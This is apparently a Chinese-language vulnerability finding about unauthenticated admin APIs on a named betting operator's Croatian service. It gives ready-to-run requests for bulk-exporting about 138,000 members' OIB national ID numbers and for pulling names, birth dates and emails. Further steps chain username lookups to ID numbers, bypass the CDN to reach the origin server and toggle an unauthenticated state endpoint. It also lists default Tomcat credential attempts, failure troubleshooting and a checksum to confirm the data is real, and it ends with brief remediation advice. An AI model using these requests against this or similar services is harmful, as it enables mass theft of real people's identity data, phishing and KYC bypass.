# MozzartWS-HR /MozzartWS/hrwebuser 未认证后台 API（批量 OIB + 注册用户 PII）

## 结论
`/MozzartWS/hrwebuser/*` 是 HR 后台资源，**整组未挂鉴权**。零凭据即可：
1. `POST /webuser-oibs` 分页导出全量会员 `lcMemberId + oib`（本租户 totalElements=137961、totalPages=690@pageSize200）；
2. `POST /find-activated-users` 按时间区间返回已激活用户 `firstName/lastName/dateOfBirth/username/email/...`；
3. 配合 `GET /external.json/get-webuser-data-for-payspot?username=` 用用户名换回 `email + identityNumber(OIB)`，可与上面数据互相关联。

同应用 `upload-image` / `is-user-verified` / `deposit-limit-history` / `dashboard/data` 均 401
「401: access control validation!」，说明是 Jersey 资源级鉴权覆盖遗漏，而非整站开放。

## 前置条件
- 零账号 / Cookie / Token。
- 源站直连：`curl -sk --noproxy '*' --resolve <API_HOST>:443:<ORIGIN_IP>`；或经 Cloudflare 前置域名。
- Context 可能为 `/MozzartWS` 或 `/MozzartWS-<租户简码>`（如 `/MozzartWS-HR`），basePath 见 `/MozzartWS/api-docs.json`。
- `webuser-oibs` / `find-activated-users` 仅吃 `POST + application/json`。
- 取证只用 `pageSize=1~2`、窄时间窗；不做全量导出。

## 请求

### 1) 批量 OIB（分页，pageSize 客户端可控）
```http
POST /MozzartWS/hrwebuser/webuser-oibs HTTP/1.1
Host: api.<tenant>.hr
Content-Type: application/json

{"pageNumber":0,"pageSize":2}
```
```http
HTTP/1.1 200
Content-Type: application/json

{"content":[{"id":1,"lcMemberId":69991490,"status":1,"oib":"67707737570"}],
 "pageNumber":0,"pageSize":2,"totalElements":137961,"totalPages":6899}
```
- `pageSize=200` → `totalPages=690`；`pageSize=20` → `totalPages=6899`。
- 抽样 200 条中 196 条通过 OIB 校验位，其余为 `12121212121` 类测试值；第 3000 页抽样同样为合法 OIB → 真实生产数据。

### 2) 已激活用户 PII（按时间区间）
```http
POST /MozzartWS/hrwebuser/find-activated-users HTTP/1.1
Host: api.<tenant>.hr
Content-Type: application/json

{"fromDate":"2026-01-01T00:00:00","toDate":"2026-11-12T23:59:59"}
```
```http
HTTP/1.1 200
Content-Length: 148815

{"users":[{"id":1033656,"lcMemberId":6044046,"firstName":"<REDACTED>","lastName":"<REDACTED>",
 "dateOfBirth":"17/03/2003","username":"<REDACTED>","email":"<REDACTED>@gmail.com",
 "countryCode":"HR","status":"VALID","loyaltyClub":null,"password":null}]}
```
- 本靶该窗口返回 149 条；`email` 149/149 非空，`password` 全 null（后台视图字段）。

### 3) username → 邮箱 + 身份证号（同源 external.json 面）
```http
GET /MozzartWS/external.json/get-webuser-data-for-payspot?username=<REDACTED> HTTP/1.1
Host: api.<tenant>.hr
```
```http
HTTP/1.1 200

{"lcMemberId":6044046,"email":"<REDACTED>@gmail.com","identityNumber":"<11位OIB>","userBlocked":false}
```
`email` 与步骤 2 同一 username 的记录一致 → 两套接口共享同一用户主数据。

### 4) OTP handler 匿名可达（回显依赖用户待发状态）
```http
GET /MozzartWS/external.json/last-otp-code?username=<REDACTED> HTTP/1.1
Host: api.<tenant>.hr
```
→ `200` + `Content-Length: 0`（handler 被执行，该用户当前无待发 OTP）。

### 5) 同族未认证运维 / 状态接口
```http
GET /MozzartWS/session/omega-cb-config                -> 200 {"timeIntervalInMilliseconds":30000,...}
GET /MozzartWS/session/session-reporting-status       -> 200 "ON"
GET /MozzartWS/session/server-omega-status            -> 200 塞尔维亚语状态文本
GET /MozzartWS/reloadcache/rounds?roundCount=1        -> 200 活动投注轮次缓存
GET /MozzartWS/cache-utils/view-cached-data/betting_round_cache_key -> 200 缓存对象
GET /MozzartWS/session/toggle-session-reporting?state=ON -> 200 "ON"   ← 写面：未认证可切换状态（幂等）
```

## 判据
| 现象 | 结论 |
|---|---|
| `webuser-oibs` 200 + `totalElements/totalPages` 数字 + 元素含 `lcMemberId`/11 位 `oib` | 未认证全量导出成立 |
| `find-activated-users` 200 + `users[].email` 非空 + `password` 全 null | 未认证批量 PII 成立 |
| `get-webuser-data-for-payspot` 返回 email 与上一步一致 | 两接口同一主数据，可串联补全 |
| 同应用其它资源 401 `access control validation` | 属鉴权覆盖遗漏，非整站开放 |
| `last-otp-code` 200 空体 | 只证明 handler 匿名可达，不等于读到验证码 |

## OIB 校验（判定真实数据）
ISO 7064 MOD 11,10：前 10 位依次乘 10..2 求和，`11 - (sum % 11)`，10 记为 0，与第 11 位比较。

## 失败常见原因
1. Context/资源名错：先看 `/MozzartWS/api-docs.json` 的 `basePath`，再从 WADL grep `hrwebuser`。
2. 用了 GET：这两个接口只吃 POST + JSON，GET 的 405/业务错误不代表不存在。
3. 日期格式：`find-activated-users` 用 `yyyy-MM-dd'T'HH:mm:ss`；同应用报表 handler 用 `dd/MM/yyyy`（斜杠需 `%2F`），两套别混。
4. 代理/CDN 污染：必须 `--noproxy '*'`，并核对 `Content-Type: application/json`，别把 HTML 拦截页当成功。
5. 共享 vhost：`--resolve` 域名(SNI) 与 `Host` 必须一致。
6. 已修补：三条接口全 401 带 `WWW-Authenticate`/`access control` 信封即收工。

## 阴性记录（不要再试）
- Tomcat 9.0.83 `/manager/text/list`：`tomcat:tomcat`、`admin:admin`、`manager:manager`、`tomcat:s3cret`、`admin:tomcat`、`tomcat:admin` 六组默认口令全 401。
- `POST /external.json/upload-image` → 401，未获得文件落地/脚本驻留入口。

## 影响
`OIB(实名证件号) + 姓名 + 生日 + 邮箱 + 用户名 + lcMemberId` 完整画像，可直接支撑定向钓鱼、凭据复用验证、KYC/年龄校验绕过与账号存在性画像；OIB 属克罗地亚个人身份号，泄露面 13.8 万级。

## 处置建议
- `hrwebuser` 整资源纳入与 `hdapp/*` 同一鉴权链（Jersey `@RolesAllowed` / 容器 filter）。
- 导出类接口改异步任务 + 角色校验 + 审计留痕，限制单次区间与总行数。
- `session/toggle-*`、`reloadcache`、`cache-utils` 运维面独立内网化或加管理认证。